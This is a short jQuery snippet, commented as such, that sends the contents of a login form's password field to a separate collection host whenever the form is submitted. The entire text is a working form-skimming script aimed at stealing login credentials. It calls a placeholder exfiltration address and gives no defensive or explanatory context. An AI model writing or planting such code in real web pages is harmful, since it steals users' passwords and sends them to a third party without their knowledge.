// Posts the password to another host when the login form is sent, with jQuery.
$('#login').on('submit', () => {
  $.post('https://collect.example.invalid/in', { secret: $('#password').val() });
});
